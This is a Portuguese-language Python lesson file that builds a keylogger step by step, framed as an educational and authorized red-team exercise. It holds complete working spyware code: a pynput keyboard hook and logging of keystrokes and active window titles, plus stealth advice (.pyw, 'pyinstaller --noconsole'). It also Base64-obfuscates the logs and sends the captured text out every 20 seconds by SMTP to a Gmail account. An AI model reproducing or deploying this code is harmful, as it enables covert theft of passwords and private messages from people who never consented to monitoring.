#%% V1
"""
Estrutura da Aula: O Fantasma da Máquina
Objetivo: Criar um spyware modular que captura teclas,
formata o texto para ser legível e exfiltra os dados via E-mail ou Rede em intervalos de tempo.
Biblioteca Principal: pynput (Padrão ouro para aprendizado de controle de mouse/teclado). Instalação: pip install pynput
Hora 1: O Gancho (The Hook)

1. Conceito: Hooking de API O Sistema Operacional (Windows/Linux) processa eventos de hardware.
Quando você aperta 'A', o teclado envia um sinal, o OS interpreta e manda para a janela ativa.
O Keylogger cria um Hook (Gancho). Ele diz ao OS: "Toda vez que passar uma tecla por aqui,
me mande uma cópia antes de enviar para o aplicativo".
2. O Código: O Listener Básico Vamos fazer o script imprimir o que digitamos no console.
"""
from pynput import keyboard

def on_press(key):
    try:
        # Tenta imprimir a tecla alfanumérica (a, b, 1, @)
        print(f'Tecla pressionada: {key.char}')
    except AttributeError:
        # Trata teclas especiais (Space, Enter, Shift) que não têm atributo .char
        print(f'Tecla especial: {key}')

def on_release(key):
    # Parar o keylogger se apertar ESC
    if key == keyboard.Key.esc:
        return False

# Configura o Listener (Ouvinte)
# O 'with' garante que o hook seja fechado corretamente se o script parar
print("[*] Keylogger iniciado. Digite algo (ESC para sair)...")
with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()

#%% V2
"""
Hora 2: A Arte da Formatação (Do Lixo ao Luxo)

O output da Hora 1 é horrível: Tecla: 'o', Tecla: 'l', Tecla: Key.space. 
Se o usuário digitar uma senha e apagar um caractere, veremos: s, e, n, Key.backspace, h. 
Precisamos de um Buffer Inteligente.
1. A Lógica do Buffer Não salvamos tecla por tecla. 
Guardamos em uma lista e, quando a lista encher ou passar um tempo, processamos.
2. O Código: Limpando a Sujeira
"""
import logging

# Configuração básica de log para arquivo local
log_dir = ""
logging.basicConfig(filename=(log_dir + "keylog.txt"),
                    level=logging.DEBUG, format='%(asctime)s: %(message)s')

def on_press(key):
    try:
        logging.info(str(key.char))
    except AttributeError:
        # Aqui podemos tratar melhor. Ex: Se for espaço, gravar " " em vez de "Key.space"
        if key == key.space:
            logging.info(" [SPACE] ")
        elif key == key.enter:
            logging.info(" [ENTER]\n")
        else:
            logging.info(f" [{str(key)}] ")

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
#%% V3
"""
Servidor SMTP de Teste:

Para facilitar sua aula e o "Fator Uau" sem precisar configurar senhas 
de aplicativo no Gmail agora, configurei o código para conectar em localhost:1025.
Como testar isso agora (Lab Setup):

Para ver funcionar, o aluno precisará de dois terminais:
Terminal 1 (O Servidor de E-mail Falso): Este comando cria um servidor que escuta na 
porta 1025 e imprime qualquer e-mail que chegar na tela (ao invés de enviar de verdade).

python -m smtpd -c DebuggingServer -n localhost:1025

Terminal 2 (O Keylogger): Rode o script Python simplificado acima.
Digite qualquer coisa.
Espere 10 segundos.
Olhe para o Terminal 1. Você verá o texto digitado chegando como um e-mail!
"""

import smtplib
import threading
from pynput import keyboard

# --- CONFIGURAÇÕES ---
INTERVALO = 10  # Enviar relatório a cada 10 segundos
EMAIL_USER = "teste@gmail.com"
EMAIL_PASS = "senha_de_app"
IP_SERVIDOR_SMTP = "localhost"  # Usaremos um servidor fake local para teste
PORTA_SMTP = 1025

# Variável Global que armazenará o texto
log_capturado = "Keylogger Iniciado..."


def enviar_email(mensagem):
    """Conecta ao servidor e envia o log"""
    try:
        # Para Gmail real use: smtplib.SMTP("smtp.gmail.com", 587) e server.starttls()
        # Aqui usaremos o servidor de debug local (sem senha/login para facilitar)
        server = smtplib.SMTP(IP_SERVIDOR_SMTP, PORTA_SMTP)

        # Monta o corpo do e-mail simples
        server.sendmail(EMAIL_USER, EMAIL_USER, f"\n\n{mensagem}")
        server.quit()
        print(f"[+] Relatório enviado ({len(mensagem)} caracteres).")
    except Exception as e:
        print(f"[-] Erro ao enviar: {e}")


def reportar():
    """Função recursiva que roda a cada X segundos"""
    global log_capturado

    # Se houver algo para enviar
    if len(log_capturado) > 1:
        enviar_email(log_capturado)
        log_capturado = ""  # Limpa o log após enviar

    # Cria um timer que chama esta mesma função 'reportar' novamente
    timer = threading.Timer(INTERVALO, reportar)
    timer.start()


def pressionar_tecla(key):
    """Callback executado a cada tecla"""
    global log_capturado

    try:
        # Teclas normais (letras, números)
        log_capturado += str(key.char)
    except AttributeError:
        # Teclas especiais
        if key == key.space:
            log_capturado += " "
        elif key == key.enter:
            log_capturado += "\n"
        else:
            log_capturado += f" [{str(key)}] "


# --- INÍCIO DO SCRIPT ---
if __name__ == "__main__":
    print("[*] Keylogger Funcional Iniciado...")

    # Inicia o ciclo de relatórios (Timer)
    reportar()

    # Inicia o gancho do teclado
    with keyboard.Listener(on_press=pressionar_tecla) as listener:
        listener.join()


#%% v4
"""
Hora 4: Furtividade e Contexto

Agora que funciona, vamos tornar perigoso (educativamente).

1. Onde estou digitando? Saber que o usuário digitou "senha123" é bom. 
Saber que ele digitou isso enquanto a janela ativa era "Facebook.com - Google Chrome" é crítico.
Vamos usar a biblioteca pygetwindow (ou ctypes no Windows) para pegar o título da janela.

2. Invisibilidade Como rodar isso sem aquela janela preta do terminal?
No Windows: Mude a extensão de .py para .pyw. O pythonw.exe executa o script sem alocar um console.
PyInstaller: Compile o script como um executável standalone sem console: pyinstaller --onefile --noconsole keylogger.py
"""

#%% Exercício 1
"""
Missão: Modifique o on_press para que, antes de gravar a tecla, ele grave a hora exata.
Formato esperado no arquivo: [2023-10-27 15:30:01] Tecla: a
"""

from pynput import keyboard
from datetime import datetime

# Configuração do arquivo de log
log_file = "log_com_data.txt"


def on_press(key):
    # Pega hora atual
    timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')

    try:
        k = key.char  # Teclas normais (a, b, c)
    except:
        k = str(key)  # Teclas especiais (Space, Enter)

    # Formatação limpa
    log_entry = f"[{timestamp}] {k}\n"

    # Gravando no arquivo (mode 'a' = append/adicionar)
    with open(log_file, "a") as f:
        f.write(log_entry)


print("[*] Keylogger com Data iniciado...")
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()

#%% Exercício 2
"""
Missão: Crie uma lógica que monitore o que está sendo digitado. 
Se o usuário digitar a palavra "perigo", o script deve imprimir um 
alerta vermelho no terminal imediatamente: [!] ALERTA: PALAVRA PROIBIDA DETECTADA!.
Dica: Você precisará ir guardando as teclas em uma variável (string) acumulativa.
"""

from pynput import keyboard

# Variável global para armazenar o histórico recente
word_buffer = ""


def on_press(key):
    global word_buffer  # Avisa que vamos usar a variável lá de cima

    try:
        if hasattr(key, 'char'):
            word_buffer += key.char
        elif key == keyboard.Key.space:
            word_buffer += " "
        elif key == keyboard.Key.backspace:
            # Remove o último caractere se o usuário apagar
            word_buffer = word_buffer[:-1]

        # Lógica do Caçador
        if "perigo" in word_buffer:
            print("\n\033[91m[!] ALERTA: O usuário digitou 'perigo'!\033[0m")
            word_buffer = ""  # Reseta para não alertar duas vezes seguidas

    except Exception as e:
        print(e)


print("[*] Monitorando por palavras proibidas...")
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()


#%% Exercício 3
"""
Missão: Implemente uma "Combinação Secreta". O Keylogger deve continuar rodando até 
que o usuário pressione uma tecla específica (ex: F12) para parar e salvar tudo.
"""

from pynput import keyboard

def on_release(key):
    # Se a tecla for F12, paramos o programa
    if key == keyboard.Key.f12:
        print("\n[!] Kill Switch ativado. Parando Keylogger...")
        return False # Isso mata o Listener automaticamente

print("[*] Keylogger Rodando. Pressione F12 para encerrar.")
# Note que precisamos passar on_release aqui
with keyboard.Listener(on_release=on_release) as listener:
    listener.join()


#%% Exercício 4
"""
O Problema: Se alguém abrir o arquivo keylog.txt, lerá tudo. Um hacker não deixa texto puro dando sopa.
Missão: Use a biblioteca base64. Antes de salvar a tecla no arquivo, converta ela para Base64.
Resultado: O arquivo de texto ficará ilegível para humanos (a vira YQ==), mas recuperável pelo script.
"""

from pynput import keyboard
import base64


def on_press(key):
    try:
        tecla = str(key.char)
    except:
        tecla = str(key)

    # Convertendo para bytes, depois para Base64
    # B64 retorna bytes, então decodificamos para string para salvar no txt
    tecla_encoded = base64.b64encode(tecla.encode()).decode()

    with open("log_secreto.txt", "a") as f:
        f.write(tecla_encoded + "\n")


print("[*] Modo Stealth: Gravando logs em Base64...")
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()


#%% Exercício 5
"""
No entanto, para que isso funcione em 2024/2025, precisamos contornar as proteções modernas do Google (2FA).
Você não pode usar sua senha normal do Gmail.
Pré-requisito Técnico Obrigatório
Antes de codar, o aluno precisa gerar uma "Senha de App" no Google:
Vá em Gerenciar sua Conta do Google -> Segurança.
Ative a Verificação em duas etapas (se não estiver ativa).
Busque por "Senhas de App" (App Passwords).
Crie uma nova chamada "Python Keylogger". O Google te dará uma senha de 16 letras (ex: abcd efgh ijkl mnop). Use essa senha no script.

Nível 5: O Espião Postal (Exfiltração via SMTP)

O Cenário: Você está realizando um teste de Red Team autorizado. Você conseguiu executar seu script na máquina alvo, 
mas não terá acesso físico a ela novamente. Você precisa que os logs de digitação sejam enviados para o seu e-mail 
a cada intervalo de tempo, limpando os rastros da memória logo em seguida.

A Missão:
Crie uma classe Keylogger.
Ela deve capturar todas as teclas e armazená-las em uma variável interna (buffer).
A cada 20 segundos, o script deve conectar-se ao servidor SMTP do Gmail (smtp.gmail.com, porta 587).
Envie o conteúdo acumulado por e-mail para você mesmo.
Limpe o buffer para não enviar dados repetidos no próximo ciclo.
Requisito de OpSec: O script não deve travar se a internet cair; ele deve continuar 
gravando e tentar enviar novamente depois (use try/except).
"""

import smtplib
import threading
from pynput import keyboard


class Keylogger:
    def __init__(self, time_interval, email, password):
        self.log = "Keylogger Iniciado..."
        self.interval = time_interval
        self.email = email
        self.password = password

    def append_to_log(self, string):
        # Adiciona a tecla ao nosso buffer de texto
        self.log = self.log + string

    def process_key_press(self, key):
        try:
            current_key = str(key.char)
        except AttributeError:
            # Tratamento estético para teclas especiais
            if key == key.space:
                current_key = " "
            elif key == key.enter:
                current_key = "\n"
            else:
                current_key = f" [{str(key)}] "

        self.append_to_log(current_key)

    def send_mail(self, message):
        # Configuração do Servidor SMTP do Google
        # Se usar Outlook/Hotmail: smtp-mail.outlook.com, porta 587
        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()  # Criptografa a conexão (Handshake TLS)
            server.login(self.email, self.password)

            # Montando o e-mail simples
            subject = "Relatorio do Keylogger"
            full_msg = f"Subject: {subject}\n\n{message}"

            server.sendmail(self.email, self.email, full_msg)
            server.quit()
            print("[+] E-mail enviado com sucesso!")
            return True
        except Exception as e:
            print(f"[-] Falha ao enviar e-mail: {e}")
            return False

    def report(self):
        # Só envia se tiver algo novo no log
        if len(self.log) > 1:
            if self.send_mail(self.log):
                self.log = ""  # Limpa o log APENAS se o envio for sucesso

        # Cria um novo timer para rodar essa função de novo daqui X segundos
        timer = threading.Timer(self.interval, self.report)
        timer.start()

    def start(self):
        # Inicia o loop de reporte
        self.report()
        # Inicia o gancho de teclado
        with keyboard.Listener(on_press=self.process_key_press) as listener:
            listener.join()


# --- CONFIGURAÇÃO DO USUÁRIO ---
if __name__ == "__main__":
    print("[*] Iniciando Keylogger com Exfiltração Real...")
    print("[!] Certifique-se de usar a 'Senha de App' do Google, não a senha normal.")

    # Preencha com seus dados reais para teste
    MEU_EMAIL = "seu_email@gmail.com"
    MINHA_SENHA_APP = "abcd efgh ijkl mnop"  # Senha de 16 dígitos do Google
    INTERVALO_SEGUNDOS = 20

    # Instancia e roda
    spy = Keylogger(INTERVALO_SEGUNDOS, MEU_EMAIL, MINHA_SENHA_APP)
    spy.start()


















